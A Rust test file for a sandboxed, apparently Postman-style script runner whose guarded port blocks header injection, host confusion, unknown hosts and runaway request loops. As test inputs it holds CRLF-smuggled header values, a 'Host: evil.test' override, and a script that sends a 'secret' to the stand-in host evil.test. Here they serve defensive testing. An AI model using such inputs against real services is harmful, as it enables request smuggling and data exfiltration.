use super::quickjs::QuickJs;
use super::*;
use std::cell::RefCell;

fn asked(url: &str) -> ScriptRequest {
    ScriptRequest {
        url: url.into(),
        ..ScriptRequest::default()
    }
}

#[test]
fn a_request_goes_out_as_the_script_wrote_it() {
    let out = Outgoing::of(&ScriptRequest {
        method: "post".into(),
        url: "https://api.test:8443/a b?x=1#top".into(),
        headers: vec![
            ("X-A".into(), "1".into()),
            ("Content-Length".into(), "99".into()),
        ],
        body: b"hi".to_vec(),
    })
    .unwrap();
    assert_eq!(
        (out.https, out.host.as_str(), out.port),
        (true, "api.test", 8443)
    );
    assert_eq!(
        String::from_utf8(out.raw).unwrap(),
        "POST /a%20b?x=1 HTTP/1.1\r\nHost: api.test:8443\r\nX-A: 1\r\nContent-Length: 2\r\n\r\nhi"
    );
    let plain = Outgoing::of(&asked("api.test?q=1")).unwrap();
    assert_eq!((plain.https, plain.port), (false, 80));
    assert!(plain.raw.starts_with(b"GET /?q=1 HTTP/1.1\r\n"));
}

/// The host is checked once, so the text must not be able to name another.
#[test]
fn a_request_cannot_be_made_into_two_or_name_another_host() {
    for url in [
        "",
        "ftp://api.test/",
        "http://",
        "http://{{base}}/",
        "http://api.test/\r\nX: 1",
        "http://api.test\\evil.test/",
    ] {
        assert!(Outgoing::of(&asked(url)).is_err(), "{url:?}");
    }
    let named = Outgoing::of(&asked("http://api.test@evil.test/")).unwrap();
    assert_eq!(named.host, "evil.test");
    for (name, value) in [("X", "1\r\nY: 2"), ("X\r\nY", "1"), ("Host", "evil.test")] {
        let request = ScriptRequest {
            headers: vec![(name.into(), value.into())],
            ..asked("http://api.test/")
        };
        assert!(Outgoing::of(&request).is_err(), "{name:?}: {value:?}");
    }
}

/// Runs `script` with a port that may send to api.test, unless the scope
/// decides and refuses everything. The answer is its outcome and what was
/// sent.
fn run(script: &str, by_scope: bool) -> (ScriptOutcome, Vec<String>) {
    let sent = RefCell::new(Vec::new());
    let hosts = ScriptHosts::new(by_scope, ["API.test".to_string()]);
    let refuse = |_: &Outgoing| by_scope.then(|| "out of scope".to_string());
    let wire = |o: &Outgoing| {
        sent.borrow_mut().push(o.url());
        Ok(Answer {
            raw: Arc::from(&b"HTTP/1.1 200 OK\r\nX-R: 1\r\n\r\n{\"t\":\"v1\"}"[..]),
            time_ms: Some(5),
        })
    };
    let mut port = GuardedPort::new(&hosts, &refuse, &wire);
    let mut vars = Vars::default();
    vars.set("base", "http://api.test");
    let input = ScriptInput {
        vars,
        rules: ScriptRules::within(Duration::from_secs(30)),
        ..ScriptInput::default()
    };
    let mut out = QuickJs.run(script, input, &mut port);
    out.notes.extend(port.take_notes());
    (out, sent.into_inner())
}

#[test]
fn the_answer_reaches_the_callback_which_may_send_again() {
    let (out, sent) = run(
        r#"pm.sendRequest({url: "{{base}}/login", method: "POST", body: {mode: "raw", raw: "u"}}, (err, res) => {
  pm.variables.set("token", res.json().t);
  pm.test("answer", () => { pm.expect(err).to.be.null; pm.expect(res).to.have.status(200); res.to.have.header("x-r"); });
  pm.sendRequest("{{base}}/second", () => pm.variables.set("second", "yes"));
});
pm.test("promise", async () => {
  const res = await pm.sendRequest("{{base}}/third");
  pm.expect(res.responseTime).to.equal(5);
});
pm.variables.set("first", "yes");"#,
        false,
    );
    assert_eq!(out.ended, None);
    let set: Vec<&Effect> = out.effects.iter().collect();
    assert!(
        matches!(set[0], Effect::SetVar { name, .. } if name == "first"),
        "the script's own code runs before any answer: {set:?}"
    );
    assert_eq!(set.len(), 3, "{set:?}");
    let passed = |t: &(String, TestOutcome)| t.1 == TestOutcome::Passed;
    assert!(
        out.tests.len() == 2 && out.tests.iter().all(passed),
        "{:?}",
        out.tests
    );
    assert_eq!(sent.len(), 3, "{sent:?}");
    assert!(sent[0].ends_with("/login"), "{sent:?}");
}

#[test]
fn a_host_the_run_does_not_know_is_refused_and_the_user_is_told() {
    let script = r#"pm.sendRequest("http://evil.test/?t=secret", (err) => pm.variables.set("err", err.message));"#;
    let (out, sent) = run(script, false);
    assert!(sent.is_empty(), "{sent:?}");
    assert_eq!(out.effects.len(), 1, "the callback hears of it");
    assert_eq!(out.notes.len(), 1);
    let note = &out.notes[0];
    assert!(
        note.contains("http://evil.test/ was not sent") && !note.contains("secret"),
        "{note}"
    );

    let (out, sent) = run(r#"pm.sendRequest("http://api.test/", () => {});"#, true);
    assert!(sent.is_empty(), "{sent:?}");
    assert!(out.notes[0].ends_with("out of scope"), "{:?}", out.notes);
}

#[test]
fn a_script_that_keeps_sending_is_stopped_at_the_limit() {
    let (out, sent) = run(
        "(function again() { pm.sendRequest('http://api.test/', again); })();",
        false,
    );
    assert_eq!(sent.len(), 50);
    let why = out.ended.unwrap_or_default();
    assert!(why.contains("50 requests at most"), "{why}");
}
